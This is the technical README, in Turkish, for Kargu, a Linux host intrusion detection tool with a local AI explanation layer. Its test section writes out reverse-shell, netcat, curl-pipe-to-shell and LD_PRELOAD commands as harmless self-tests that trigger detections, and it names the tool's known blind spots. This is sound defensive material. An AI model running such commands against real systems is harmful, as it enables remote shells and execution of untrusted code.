# Kargu — koruma kalkanı

Kargu, Linux iş istasyonları için host tabanlı bir saldırı algılama ve
önleme kalkanıdır (HIDS/EDR). Açık portları süreçlerle eşler; dış
bağlantıları, ters kabukları, takılan cihazları, `/tmp` ve İndirilenler'e
düşen betikleri, şüpheli çalıştırmaları, ptrace/LD_PRELOAD enjeksiyonlarını,
çekirdek modüllerini ve sysctl sertliğini izler. Her kritik olayda
masaüstünde uyarır.

Bu belge teknik ayrıntıları anlatır. Kullanıcılar ve yöneticiler için
adım adım anlatım: [Kargu Kullanım Kılavuzu](kilavuz/kargu-kullanim-kilavuzu.html)
(kurulu sistemde `/usr/share/doc/kargu/kargu-kullanim-kilavuzu.html`).

Olaylar **yerel Ollama** modeline Türkçe açıklama ve risk skoru için
sorulur. Model yanıt vermezse, zaman aşımına uğrarsa ya da hiç kurulu
değilse **deterministik kural motoru** kesintisiz çalışır. Kullanıcıya
giden uyarı hiçbir zaman YZ'yi beklemez.

## 1. Mimari ve veri akışı

```
                      ┌────────────────────── kargud (root, systemd) ─────────────────────┐
 çekirdek             │                                                                    │
 ─────────            │  Algılayıcılar (her biri ayrı iş parçacığı)                       │
 proc connector ──────┼─▶ surec    exec + ptrace olayları                                  │
 NETLINK uevent ──────┼─▶ cihaz    USB/Thunderbolt/PCI/ağ arayüzü + sysfs                  │
 /proc/net/* ─────────┼─▶ ag       port↔süreç, dış bağlantı, ters kabuk, DNS, trafik       │
 inotify ─────────────┼─▶ dosya    /tmp, /dev/shm, İndirilenler, eklentiler, ld.so.preload │
 fanotify (engelle) ──┼─▶ fanotify execve İZİN/RET (çekirdek bekler, YZ beklenmez)          │
 /proc/sys, modules ──┼─▶ sertlik  sysctl sapması, yeni modül, kalkan bütünlüğü            │
                      │        │ Olay{tür, özne, telemetri, işaretler}                     │
                      │        ▼                                                           │
                      │  kural motoru ── anında skor + açıklama + adımlar (deterministik)  │
                      │        ▼                                                           │
                      │  sıkıştırıcı ── tekrar birleştirme + tür başına kova + özet        │
                      │        ├──────────▶ yayın (IPC) + /var/lib/kargu/olaylar.jsonl     │
                      │        ▼ skor ≥ yz_esik                                            │
                      │  YZ kuyruğu (16) ─▶ YZ iş parçacığı ─▶ Ollama /api/chat (yerel)    │
                      │                        │ başarı: "guncelleme" (aynı olay kimliği)  │
                      │                        │ hata/zaman aşımı/devre açık: sessiz,      │
                      │                        │ kural sonucu geçerli                      │
                      └────────────────────────┼───────────────────────────────────────────┘
                                               ▼
                         /run/kargu/kargu.sock (0660 root:kargu, SO_PEERCRED)
                                               ▼
                 kargu izle --bildirim (kullanıcı oturumu, ayrıcalıksız)
                 → BacakOS compositor bildirimi (bacak-ipc) ya da notify-send
```

### Ayrıcalık ayrımı

* **kargud** root olarak çalışır; yetkileri systemd'nin
  `CapabilityBoundingSet` ayarıyla sınırlanır: NET_ADMIN, SYS_ADMIN,
  SYS_PTRACE, DAC_*, KILL, CHOWN.
  `ProtectSystem=strict` altında `/etc/kargu`, `/etc/sysctl.d` ve
  `/var/lib/kargu` yazılabilir. Karantina ve geri yükleme için kullanıcı
  alanları (`/tmp`, `/var/tmp`, `/dev/shm`, `/run/user`, `/run/lock`,
  `/home`) da yazılabilir. Bu alanlarda root dosyaları yol adıyla değil
  tanımlayıcı üzerinden açar. Hiçbir yol bileşeninde sembolik bağ
  izlenmez, FIFO'da beklenmez, açılan şeyin düzenli dosya olduğu
  doğrulanır (`src/guvenli.rs`).
* **kargu** istemcisi ayrıcalıksızdır. Soket `0660 root:kargu` izniyle
  açılır. Kimlik doğrulamayı çekirdek yapar: `SO_PEERCRED` uid ve pid'i
  verir, grup bilgisi `/proc/<pid>/status` dosyasından okunur. Okuma için
  `kargu`, eylem için `sudo` grubu gerekir; bu adlar `okuyucu_grubu` ve
  `yonetici_grubu` ayarlarıyla değiştirilebilir. Paylaşılan bir sır yoktur,
  dolayısıyla imza anahtarı da çalınamaz. "İmzalı IPC" yerine bu model
  seçildi, çünkü yerel makinede çekirdeğin verdiği kimlikten daha güçlü
  bir doğrulama yoktur. Okuyucular toplam 32 bağlantıyla, kullanıcı başına
  4 bağlantıyla sınırlıdır. Root ve yönetici grubu için ayrıca 16 yuva
  ayrılır, böylece okuyucular yöneticileri dışarıda bırakamaz. Boşta kalan
  istek bağlantısı 60 sn sonra, okumayan abone 10 sn sonra düşer.
* **Eylemler** (süreç sonlandırma, cihaz engelleme, karantina, izin
  listesine ekleme) hiçbir zaman kural ya da YZ kararıyla kendiliğinden
  çalışmaz; yalnız önerilir ve kullanıcı ister. Hedefler sıkı doğrulanır:
  pid 1 ve kalkan sonlandırılamaz. Olaydan gelen sonlandırma hedefi
  `pid:başlangıç` biçimindedir: süreç pidfd ile tutulur, PID bu arada
  başka bir sürece geçmişse işlem reddedilir. USB hedefi `1-2.3` biçiminde olmalıdır,
  karantina yalnız geçici dizinlerde ve `/home` altında yapılır. Geri
  yüklenen dosya karantinaya alınırken kaydedilen asıl sahibine verilir.

### YZ katmanı ve kural motoru

| Durum | Davranış |
|---|---|
| Ollama yanıt verdi (≤ `yz_zaman_asimi_ms`) | `guncelleme` yayınlanır: Türkçe özet, neden ve adımlar |
| Bağlantı reddedildi / zaman aşımı / bozuk JSON / HTTP hatası | Kural sonucu geçerli kalır; hata günlüğe ve `kargu durum` çıktısına yazılır |
| Art arda `yz_hata_siniri` hata | Devre açılır; YZ `yz_bekleme_sn` boyunca hiç denenmez, sonra tek deneme yapılır |
| YZ kuyruğu dolu (olay fırtınası) | O olay YZ'siz kalır, sayaç artar |
| `yz_etkin = hayir` | Yalnız kural motoru çalışır |

**İstem enjeksiyonuna karşı önlemler.** Komut satırları, dosya içerikleri
ve cihaz adları saldırganın denetiminde olabilir. Bu yüzden:

1. YZ şemaya bağlı JSON döndürmek zorundadır (Ollama `format`).
2. Son skor `max(kural, yz)` olarak hesaplanır; YZ skoru yalnız
   **yükseltebilir**. YZ kurala göre çok daha düşük risk görürse kuralın
   açıklaması başta kalır, YZ'ninki "not" olarak eklenir.
3. YZ eylem olarak yalnız izinli kodlardan birini seçebilir. Hedefi (pid,
   yol, cihaz) her zaman kural motoru telemetriden verir. Kuralda karşılığı
   olmayan bir YZ eylemi düşürülür.
4. Denetim karakterleri temizlenir; böylece terminal kaçış dizileri
   bildirime ya da terminale sızamaz.
5. Telemetri makineden çıkmaz. Loopback dışındaki bir `yz_adres` ancak
   `yz_uzak_izin = evet` ile kabul edilir. Loopback portunu herhangi bir
   yerel kullanıcı açabilir. Bu yüzden kargud göndermeden önce dinleyen
   soketin sahibine bakar (`/proc/net/tcp`). Sahip root ya da `ollama`
   kullanıcısı değilse hiçbir şey gönderilmez ve kural sonucu kullanılır.

### Uyarı sıkıştırma (rate-limit / dedup)

* **Tekrar birleştirme:** Aynı (tür, özne) çifti `tekrar_penceresi_sn`
  içinde tekrar gelirse yayınlanmaz, yalnız sayılır. Önemi öncekinden
  yüksekse hemen yayınlanır.
* **Kova:** Yüksek önemin altındaki olaylar için tür başına jeton kovası
  kullanılır. Yüksek ve Kritik olaylar kovaya hiç takılmaz.
* **Özet:** Bastırılan her şey 10 sn'de bir "N kez daha tekrarlandı" ya
  da "N düşük önemli olay bastırıldı" satırına dönüşür. Hiçbir sayaç
  sessizce kaybolmaz.
* **İstemci:** Aynı olay kimliği için YZ güncellemesi ikinci bir bildirim
  üretmez; yalnız önem yükselirse yeni bildirim çıkar.
* **Bildirim seli:** İlk uyarı hemen gösterilir; sonraki 30 saniyede
  gelenler biriktirilir ve tek özet balonu ("12 yeni uyarı (2 kritik)")
  olarak çıkar. notify-send yolunda balon öncekinin yerine geçer (`-r`),
  ekranda en fazla bir Kargu balonu durur ve 7–15 saniyede kendiliğinden
  kapanır (critical aciliyet kullanılmaz; bildirim sunucuları onu tıklanana
  dek tutar). Balona tıklamak Kargu panelini açar.

### Hata toleransı (fail-safe / fail-closed)

| Bileşen | Kargu çökerse / hata verirse |
|---|---|
| Kural motoru, algılayıcılar | systemd `Restart=always`, 1 sn sonra yeniden başlar |
| fanotify (çalıştırma engeli) | **fail-open:** fd kapanır, çekirdek bekleyen tüm exec'lere izin verir. Karar hatasında da izin verilir; sistemin kilitlenmesi daha büyük bir risktir |
| USB `engelle` | Düzgün kapanışta `authorized_default` eski değerine döner (fail-safe). Çökmede yeni USB cihazları yetkisiz kalır (**fail-closed**), servis hemen döner |
| YZ | Her durumda kural motoru çalışır (yukarıdaki tablo) |
| Taşma (proc connector ENOBUFS, inotify Q_OVERFLOW) | `kalkan.durum` olayı üretilir: kullanıcı kör noktadan haberdar olur |

## 2. Dizin yapısı ve teknoloji

```
kargu/
├── Cargo.toml              cargo-deb paket tanımı
├── src/
│   ├── lib.rs
│   ├── ayar.rs             /etc/kargu/kargu.conf
│   ├── olay.rs             Olay, Tür, Önem
│   ├── kural.rs            deterministik motor: taban + işaret ağırlıkları, adımlar
│   ├── yz.rs               Ollama istemcisi, JSON şeması, devre kesici, birleştirme
│   ├── analiz.rs           hat: kural → sıkıştırma → yayın → YZ kuyruğu
│   ├── sikistir.rs         tekrar birleştirme + kova + özet
│   ├── portlar.rs          /proc/net/{tcp,udp}{,6} ↔ /proc/<pid>/fd eşlemesi
│   ├── ag.rs               dinleyen port, dış bağlantı, ters kabuk, DNS, trafik
│   ├── cihaz.rs            NETLINK_KOBJECT_UEVENT + sysfs, USB yetkilendirme
│   ├── surec.rs            proc connector: exec + ptrace
│   ├── dosya.rs            inotify: geçici dizinler, İndirilenler, eklentiler
│   ├── fanotify.rs         FAN_OPEN_EXEC_PERM çalıştırma denetimi
│   ├── tara.rs             durağan içerik / komut satırı kalıpları
│   ├── sertlik.rs          sysctl profili, modül listesi, bütünlük
│   ├── eylem.rs            süreç sonlandır, USB, karantina, izin
│   ├── izin.rs             /etc/kargu/izinler.conf
│   ├── ipc.rs              Unix soketi sunucusu + istemci yardımcıları
│   ├── proc.rs, sha256.rs
│   ├── yonetim.rs          cihaz listesi, izin silme, karantina, ayar değiştirme
│   └── bin/{kargud,kargu}.rs
├── panel/                  kargu-panel: Slint + BacakOsSDK grafik arayüzü (ayrı paket)
│   ├── ui/app.slint        görünüm: 7 sayfa, onay penceresi, bildirim şeridi
│   ├── src/main.rs         akış + yoklama iş parçacıkları, eylemler
│   └── paket/              .desktop ve simge
└── paket/
    ├── kargud.service          sistem servisi (yetki sınırlı)
    ├── kargu-bildirim.service  kullanıcı servisi (masaüstü uyarıları)
    ├── kargu.conf, izinler.conf, 99-kargu-sertlik.conf
    └── debian/{postinst,prerm,postrm}
```

* **Dil:** Rust (std iş parçacıkları). Bağımlılık olarak yalnız
  `serde_json` ve `libc` kullanılır.
* **Çekirdek arayüzleri:** eBPF yerine çekirdeğin hazır arayüzleri
  kullanılır: proc connector, uevent netlink, inotify ve fanotify. eBPF
  için çekirdek başlıkları, BTF ya da clang gerekmez; 5.0 ve üstü her
  Debian çekirdeğinde çalışır. eBPF'in ek getireceği şey `connect()` ve
  `bind()` çağrılarını anında yakalamaktır. Kargu bunun yerine 2 sn'lik
  `/proc/net` taramasıyla yetinir.
* **YZ:** Ollama `/api/chat` (`stream:false`, `format` = JSON şeması,
  `temperature 0`) kullanılır. Bağlantı HTTP/1.0'dır; Go sunucusu bu
  sürümde parçalı (chunked) gövde göndermediği için HTTP istemci
  kitaplığına gerek kalmaz.

## 3. Kurulum

```sh
bash build-debs.sh                       # dist/amd64/kargu_*.deb, kargu-panel_*.deb
sudo apt install ./dist/amd64/kargu_*.deb ./dist/amd64/kargu-panel_*.deb
sudo adduser $USER kargu                 # postinst sudo grubunu kendiliğinden ekler
# oturumu kapatıp açın → kargu-bildirim.service masaüstü uyarılarını başlatır

# İsteğe bağlı yerel YZ:
curl -fsSL https://ollama.com/install.sh -o ollama-kur.sh && less ollama-kur.sh && sh ollama-kur.sh
ollama pull qwen2.5:3b
kargu tara /etc/hostname --yz            # YZ yanıt veriyor mu?
```

Grup üyeliği yalnız yeni oturumda geçerli olur. Kurulum sırasında gruba
eklenen ve oturumu açık olan kullanıcıya masaüstü bildirimi gider:
"Kargu kuruldu: oturumu yeniden açın". Panel de aynı durumda "Kargu'ya
erişim izni yok" der ve ne yapılacağını yazar. Oturum bilerek kendiliğinden
kapatılmaz, çünkü kaydedilmemiş iş kaybolurdu. Koruma (kargud) bu arada da
çalışır; yalnız o oturum uyarıları göremez. Oturumu kapatmadan denemek
için: `sg kargu -c kargu-panel`.

Bilerek varsayılan olarak seçilen **güvenli ayarlar**: politikalar yalnız
uyarır (`uyar`), YZ yalnız loopback adresine bağlanır, sysctl yalnız
denetlenir. Kargu ilk açılışta o an takılı USB cihazlarını izin listesine
ekler; böylece `engelle` politikasına geçildiğinde kendi klavyeniz
engellenmez.

## 4. Panel (kargu-panel)

Uygulama menüsünde **Kargu** adıyla görünür; terminalden `kargu panel`
ile de açılır. BacakOS temasını ve masaüstünün koyu modunu izler. Düğmeler
44 px'tir, yani dokunmatik tahtada parmakla kullanılabilir.

| Sayfa | İçerik |
|---|---|
| Genel bakış | Renkli kalkan (güvende / dikkat / tehdit / servis yok), son 24 saatin önem sayıları, YZ durumu, sertlik çubuğu, son önemli olaylar |
| Olaylar | Canlı akış; süzgeç çipleri (önemli, ağ, cihaz, süreç, dosya, sistem) ve arama. Ayrıntıda **Ne oldu? / Neden önemli? / Ne yapabilirsiniz?** bölümleri, eylem düğmeleri, "YZ'ye sor" ve teknik telemetri. Okunmamış önemli olaylar kenar çubuğunda rozetle gösterilir |
| Ağ | Dinleyen portlar (isteğe bağlı olarak bağlantılar da) süreç, PID ve kullanıcıyla; "Sonlandır" düğmesi |
| Cihazlar | Takılı USB cihazları: güvenilir / tanınmıyor / engelli. BadUSB ve ağ adaptörü uyarıları; Güven, Etkinleştir ve Engelle düğmeleri |
| İzinler | İzin listesi; ekleme (türe göre örnek gösterilir) ve kaldırma |
| Karantina | Geri yükleme (çalıştırma izni kaldırılarak) ve kalıcı silme |
| Ayarlar | USB ve çalıştırma politikası, YZ aç/kapa ve model, sertlik profili ayar ayar, koyu mod |

Tehlikeli ya da geri alınamaz eylemler (süreç sonlandırma, karantina,
cihaz engelleme, izin kaldırma, kalıcı silme, ayar değişikliği) onay
penceresi açar. Yönetici grubunda olmayan kullanıcı her şeyi görür, ama
eylem düğmeleri kapalıdır.

## 5. Komut satırı

```sh
kargu durum                     # koruma özeti: 24 saat, politika, YZ, sertlik, yetki
kargu ozet                      # son 24 saat: önem çubukları, en sık türler ve özneler
kargu olaylar 50 --onem yüksek --tur ag. --ara chromium
kargu olay 42                   # tek olayın tam ayrıntısı + telemetri
kargu sor 42                    # olayı YZ'ye (yeniden) sor
kargu portlar --hepsi --ara ssh
kargu cihazlar                  # USB: izinli / tanınmıyor / ENGELLİ
kargu izinler | kargu izin ekle cihaz 046d:c52b:* | kargu izin sil port tcp:8080:/usr/bin/x
kargu karantina | kargu karantina geri <ad> | kargu karantina sil <ad>
kargu politika usb engelle      # kargud birkaç saniyeliğine yeniden başlar
kargu politika model qwen2.5:7b
kargu sertlestir                # root değilseniz servisten ister (yönetici grubu)
kargu dene                      # uçtan uca öz sınama: zararsız deneme dosyası → olay → sil
kargu tamamla bash >> ~/.bashrc # ya da: eval "$(kargu tamamla zsh)"
kargu olaylar --json | jq …     # durum, ozet, olaylar, olay, portlar, cihazlar,
                                # izinler, karantina komutlarında ham JSON
```

## 6. Sertleştirme

```sh
kargu sertlik             # denetim (✔/✘ + açıklama)
sudo kargu sertlestir     # şimdi uygula + /etc/sysctl.d/99-kargu.conf
```

Profil şu ayarları içerir: `kptr_restrict=2`, `dmesg_restrict=1`,
`unprivileged_bpf_disabled=2`, `bpf_jit_harden=2`, `yama.ptrace_scope=1`,
`randomize_va_space=2`, `perf_event_paranoid=3`, `kexec_load_disabled=1`,
`ldisc_autoload=0`, `protected_{symlinks,hardlinks}=1`,
`protected_fifos=2`, `protected_regular=2`, `suid_dumpable=0`, ayrıca
ICMP yönlendirme, kaynak yönlendirme, rp_filter, syncookies ve martians
ayarları.

Bazı ayarlar **bilerek dışarıda bırakıldı**:

* `unprivileged_userns_clone=0`: Chromium ve Firefox kum havuzunu bozar.
* `modules_disabled=1`: geri alınamaz ve sürücü yüklemeyi kırar.
* `io_uring_disabled`: bazı uygulamaları bozar.
* `ptrace_scope=2`: hata ayıklamayı tamamen kapatır.

Kargud sapmaları 60 sn'de bir denetler. Uygun bir değer zayıflatılırsa
`sertlik.sapma` olayı üretir.

**Kalkanın kendini koruması:**

* Dosyalar root'a aittir: `/etc/kargu` 0755, soket 0660, durum dizini
  0700.
* Servis `OOMScoreAdjust=-900` ve `Restart=always` ile çalışır.
* `kargud`, `kargu`, servis birimi ve ayar dosyasının SHA-256 özetleri
  izlenir; değişirse `kalkan.durum` olayı üretilir.
* Kargud'a ptrace ile bağlanma girişimi `kalkan_hedef` işaretiyle kritik
  olaydır.
* `systemctl stop kargud` komutunu içeren betikler `savunma_atlatma`
  işareti alır.
* Root bir saldırgan servisi her zaman durdurabilir. Bu durumda istemci
  "koruma kapalı" bildirimi gösterir. Daha sıkı bir ortam isteyenler
  `chattr +i /etc/kargu/*` ve `RefuseManualStop=yes` kullanabilir; bunlar
  paket güncellemesini zorlaştırdığı için varsayılan değildir.

## 7. Politikalar

```ini
usb_politika = engelle            # izin listesi dışındaki yeni USB cihazı yetkisiz kalır
calistirma_politikasi = engelle   # /tmp, /dev/shm, İndirilenler ve kritik kalıplı betikler çalışmaz
```

Engellenen dosya için olay şu iki adımı önerir:
`kargu eylem karantina <yol>` ya da
`kargu eylem izin_listesine_ekle "dosya <sha256>"`. İzin verdikten sonra
dosyayı yeniden çalıştırın. Bu, "kullanıcı onayı bekle" akışıdır: çekirdek
exec'i kullanıcıyı beklerken askıda tutmaz, çünkü bu sistemi kilitler.

> `engelle` kipinde İndirilenler'den ya da geçici dizinden başlatılan
> AppImage engellenir. Güvendiğiniz AppImage için `dosya <sha256>` izni
> gerekir.

**Kapsam.** fanotify işaretleri bağlama noktasına değil dosya sistemine
(süperblok, `FAN_MARK_FILESYSTEM`) konur: kök, `/tmp`, `/var/tmp`,
`/dev/shm`, `/run/user/*` ve `/media`, `/run/media`, `/mnt`
altında sonradan bağlanan dosya sistemleri. Bu işaretler bağlama ad
alanından bağımsızdır. Bu yüzden kargud'un systemd'den aldığı özel ad
alanında (`ProtectSystem=strict`) da, kullanıcının `unshare -Urm`/bwrap
ile kurduğu ad alanı kopyalarında da çalıştırmalar denetlenir. Yeni
bağlamalar `/proc/self/mountinfo` değişikliğiyle anında işaretlenir.
Ayrı bir tmpfs olan geçici dizindeki dosya, yolu nasıl görünürse
görünsün (ör. ad alanında `/usr/bin` üzerine bağlanmış) geçici sayılır.
Süperblok işareti konamayıp bağlama işaretine düşülürse ve kargud özel
ad alanındaysa bu durum Yüksek önemde bildirilir.

**Sınırlar.**
* FUSE dosya sistemleri işaretlenmez. Bunlarda içerik okuması kullanıcı
  süreci tarafından süresiz bekletilebilir ve bu bütün çalıştırmaları
  kilitlerdi.
* fanotify yalnız `execve` edilen dosyayı görür. memfd'lere de çekirdek
  işaret koydurmaz. Bu iki durumu `engelle` kipinde süreç algılayıcısı
  exec olayında yakalar:
  * Dinamik bağlayıcıyla başlatma (`ld-linux-x86-64.so.2 /tmp/x`):
    execve edilen bağlayıcıdır, yük yalnız mmap edilir. Hedef geçici
    dizinde ya da İndirilenler'deyse süreç durdurulur.
  * Bellekten çalıştırma (`memfd_create` + `fexecve`): süreç durdurulur.

  Durdurma, izin listesinde (`dosya <sha256>`) olmayan her durumda
  `SIGKILL` ile yapılır. Bu kesin bir engel değildir: yük birkaç
  milisaniye çalışmış olabilir.

**USB `engelle`.** Açılışta takılı olup izin listesinde olmayan cihazlar
da yetkisiz bırakılır ve bildirilir. Bunlar makine kapalıyken ya da
yeniden başlatma arasında takılmış cihazlardır. Politika `engelle`'ye
çevrildiği anda takılı olan cihazlar izin listesine eklenir, böylece o
an kullanılan klavye ve fare engellenmez. Ayar değişikliği yüzünden
yapılan yeniden başlatmada `authorized_default` açılmaz. "Cihazı
etkinleştir" eylemi olaydaki cihaz kimliğine bağlıdır: porta başka bir
cihaz takılmışsa reddedilir.

## 8. Merkezî yönetim (Uzak Yönetim)

Kargu iki kipte çalışır. Kip, `kargu.conf`, panel (Ayarlar → Merkezî
yönetim) ya da `kargu politika kip …` ile seçilir:

```ini
calisma_kipi = bagimsiz   # varsayılan: tek başına, hiçbir olay makineden çıkmaz
calisma_kipi = istemci    # olaylar Uzak Yönetim sunucusuna iletilir
uzak_eylem = koruyucu     # hayir | koruyucu | hepsi
```

İstemci kipinde ayrı bir ağ istemcisi yoktur. Makine Uzak Yönetim'e
kayıtlıysa (`uzakyonetim-ajan kaydol …`), ajan kargud'un soketine
`{"istek":"uzak_abone"}` ile bağlanır ve olayları mevcut mTLS
bağlantısından sunucuya gönderir. Kayıt, sertifika ve yönetici girişi
Uzak Yönetim'in kendi düzenekleridir. Olaylar sunucunun web panelinde
**Kargu** sekmesinde tüm makineler için birlikte listelenir. Sunucu her
makinenin canlı durumunu, portlarını, cihazlarını ve karantinasını
sorgulayabilir.

| `uzak_eylem` | Sunucunun isteyebileceği eylemler |
|---|---|
| `hayir` | yok (yalnız izleme) |
| `koruyucu` | süreci sonlandır, cihazı engelle, karantinaya al |
| `hepsi` | ek olarak cihaza izin ver, izin listesine ekle |

Karar kargud'dadır, ajan ya da sunucu bunu genişletemez:

* `uzak_abone` yalnız root'a ve yalnız `istemci` kipinde açılır.
  `bagimsiz` kipte reddedilir.
* Sunucudan gelen eylem `"uzak": true` ile işaretlenir. kargud bu eylemi
  `calisma_kipi` ve `uzak_eylem` ile süzer ve günlüğe `merkez` olarak
  yazar.
* Sunucu da yalnız istemci kipini bildiren makineden olay saklar. Olaylar
  30 gün ya da makine başına 5000 kayıt tutulur. Makine filodan
  çıkarılınca olayları da silinir. Her uzak eylem sunucunun denetim
  kaydına yazılır.

Olay kayıtlarında süreç yolları, kullanıcı adları ve dosya adları vardır.
İstemci kipini açmak bu bilgilerin sunucuda saklanması demektir (KVKK).
Bu yüzden kip varsayılan olarak `bagimsiz`tır ve panel açarken onay ister.

## 9. Test: olayları canlandırma

Bir terminalde `kargu izle` çalışırken başka bir terminalde aşağıdakileri
deneyin.

| Senaryo | Komut | Beklenen olay |
|---|---|---|
| Yeni dinleyen port | `python3 -m http.server 8765` | `ag.yeni_dinleyen_port` (0.0.0.0 → yüksek) |
| Olağan dışı dış bağlantı | `nc -v 1.1.1.1 4444` | `ag.yeni_dis_baglanti` (+olağan dışı port) |
| Ters kabuk (kendi makinenizde) | `nc -lvp 4444` ve `bash -c 'bash -i >& /dev/tcp/127.0.0.2/4444 0>&1'`* | `surec.supheli_calistirma` (dev_tcp) |
| Riskli betik indirme | `printf '#!/bin/sh\ncurl x \| sh\n' > ~/İndirilenler/a.sh` | `dosya.tehlikeli` |
| /dev/shm'den çalıştırma | `cp /bin/true /dev/shm/x && /dev/shm/x` | `surec.supheli_calistirma` (gecici_dizin) |
| curl \| sh | `curl -s https://example.com \| sh` | `curl_pipe_sh` (boru zinciri) |
| LD_PRELOAD | `LD_PRELOAD=/tmp/x.so ls` | `surec.ld_preload` |
| ptrace | `sleep 100 & gdb -p $!` | ptrace_scope=1'de reddedilir; root'la → `surec.ptrace` |
| Modül | `sudo modprobe dummy` | `cekirdek.modul` (exec + /proc/modules) |
| USB | Tanımadığınız bir USB bellek ya da klavye takın | `cihaz.takildi` (HID + depolama → kritik) |
| Ağ adaptörü | USB Ethernet takın, ya da `sudo ip link add k0 type dummy` (sanal olanlar atlanır) | `cihaz.takildi` (ag_adaptoru) |
| Trafik sıçraması | `dd if=/dev/urandom bs=1M count=500 \| nc <yerel-ağ-ip> 9000` | `ag.trafik_sicramasi` |
| Sertlik gerilemesi | `sudo sysctl kernel.kptr_restrict=0` | 60 sn içinde `sertlik.sapma` |
| YZ yedeği | `sudo systemctl stop ollama`, sonra herhangi bir senaryo | kural sonucu anında gelir; `kargu durum` → devre açık |

\* Loopback'e açılan ters kabuk bilerek `ag.ters_kabuk` sayılmaz (loopback
bağlantıları atlanır). Komut satırındaki `/dev/tcp` kalıbı yine de kritik
olay üretir. Gerçek `ag.ters_kabuk` için yerel ağdaki başka bir makinede
`nc -lvp 4444` çalıştırın.

Çevrimdışı birim testleri: `cargo test`. Bu testler sahte bir Ollama
sunucusuyla zaman aşımını, devre kesiciyi, YZ'nin skoru düşürememesini,
eylem hedeflerinin kuraldan gelmesini, uevent/proc connector
ayrıştırmasını, `/proc/net` ayrıştırmasını, sıkıştırmayı ve fanotify
kararlarını doğrular.

## 10. Varsayımlar ve sınırlar

* **ASN/ülke bilgisi yok:** Çevrimdışı bir GeoIP veri tabanı paketlenmedi.
  "Olağan dışı hedef" kavramı şu üç işaretle anlatılır: genel internet,
  olağan dışı port ve daha önce dışarı çıkmamış süreç.
* **DNS tüneli:** Paket yakalama yapılmaz. Yalnız sistem çözümleyicisini
  atlayan DNS (53/853) yakalanır.
* **Bağlantı taraması 2 sn aralıklıdır:** Bu süreden kısa ömürlü bir
  bağlantı kaçabilir. Komutun kendisi exec anında görülür.
* **Dönemsel süreç taraması:** Süreç olayları taşarsa ve her 10 sn'de bir
  çalışan süreçler taranır. İmajı geçici dizinde, İndirilenler'de, silinmiş
  ya da kabuk/yorumlayıcı olan ve daha önce değerlendirilmemiş süreçler
  exec kurallarıyla değerlendirilir. Böylece geçici dizindeki bir imajdan
  fork edilip hiç exec olayı üretmeyen işçiler de en geç 10 sn içinde
  görülür.
* **İzleme kümesi:** Geçici dizinler ve İndirilenler 2 alt dizin
  derinliğine kadar izlenir. Sonradan oluşan alt dizinler izlemeye
  eklenir ve içine konmuş dosyalar taranır. Kullanıcı, İndirilenler ve
  tarayıcı profili dizinleri dakikada bir yeniden eşitlenir; silinip
  yeniden oluşturulan dizin de bu sırada izlenmeye başlar. Toplam 4096 iz
  sınırı ya da çekirdeğin `fs.inotify.max_user_watches` sınırı dolarsa
  bir kez Yüksek önemde uyarı verilir.
* **Muafiyetler dosyaya bağlıdır:** Tarayıcı ve DNS çözümleyici
  muafiyetleri süreç adına (comm) değil çalışan dosyaya bakar. Dosya
  root'a ait olmalı, sistem dizininde bulunmalı ve yolu doğrulanmış
  olmalıdır. Flatpak/Snap gibi kendi ad alanında çalışan tarayıcılar bu
  yüzden muaf sayılmaz.
* **inotify yazan süreci söylemez:** Dosya olayında süreç bilgisi yoktur;
  süreç bilgisi dosya çalıştırıldığında exec ve fanotify olaylarından gelir.
* **Bağlanmamış UDP soketleri:** Geçici aralıktaki (`ip_local_port_range`)
  UDP soketleri istemci sayılır ve "dinleyen port" uyarısı üretmez. Bu
  aralıkta dinleyen bir UDP servisi bu yüzden yeni port uyarısı almaz.
* **Politika değişikliği yeniden başlatma ister:** Panelden ya da `kargu
  politika` ile yapılan değişiklik `kargu.conf`'a yazılır, ardından kargud
  temiz çıkar ve systemd onu yeni ayarla başlatır (~1 sn).
